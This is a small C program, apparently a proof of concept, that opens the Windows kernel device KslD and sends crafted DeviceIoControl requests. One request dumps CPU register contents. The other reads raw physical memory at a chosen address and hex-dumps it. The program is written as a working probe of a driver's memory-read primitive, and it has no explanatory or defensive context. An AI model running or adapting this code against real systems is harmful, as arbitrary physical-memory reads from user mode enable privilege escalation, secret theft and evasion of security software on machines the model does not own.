#include <windows.h>
#include <stdio.h>
#pragma comment(lib, "advapi32.lib")
#define KSLD_IOCTL 0x222044
int main(void) {
    HANDLE dev = CreateFileW(L"\\\\.\\KslD", GENERIC_READ|GENERIC_WRITE,
        FILE_SHARE_READ|FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (dev == INVALID_HANDLE_VALUE) { printf("Cannot open: %lu\n", GetLastError()); return 1; }

    /* Sub-cmd 0x02: CPU regs - dump full 448 bytes */
    printf("=== Sub-cmd 0x02 (CPU regs, 448 bytes) ===\n");
    {
        unsigned char in[24] = {}; *(unsigned long*)in = 0x02;
        unsigned char out[512] = {};
        DWORD ret = 0;
        if (DeviceIoControl(dev, KSLD_IOCTL, in, 24, out, 512, &ret, NULL)) {
            printf("ret=%lu\n", (unsigned long)ret);
            for (unsigned long i = 0; i < ret && i < 128; i += 8) {
                unsigned long long v = *(unsigned long long*)(out + i);
                printf("  +%03lX: 0x%016llX\n", i, v);
            }
        } else printf("FAIL: %lu\n", GetLastError());
    }

    /* Sub-cmd 0x12: bulk physical read - try reading PA 0x1000 */
    printf("\n=== Sub-cmd 0x12 (bulk phys read) ===\n");
    {
        unsigned char in[24] = {};
        *(unsigned long*)in = 0x12;          /* sub-command */
        *(unsigned long*)(in+4) = 0;         /* processor */
        *(unsigned long long*)(in+8) = 0x1000; /* physical address */
        *(unsigned long long*)(in+16) = 0x100; /* size (256 bytes) */
        unsigned char out[4096] = {};
        DWORD ret = 0;
        if (DeviceIoControl(dev, KSLD_IOCTL, in, 24, out, 4096, &ret, NULL)) {
            printf("ret=%lu\n", (unsigned long)ret);
            for (unsigned long i = 0; i < 64; i += 8) {
                printf("  +%03lX: %02X %02X %02X %02X %02X %02X %02X %02X\n",
                    i, out[i],out[i+1],out[i+2],out[i+3],out[i+4],out[i+5],out[i+6],out[i+7]);
            }
        } else printf("FAIL: %lu\n", GetLastError());
    }

    CloseHandle(dev);
    return 0;
}
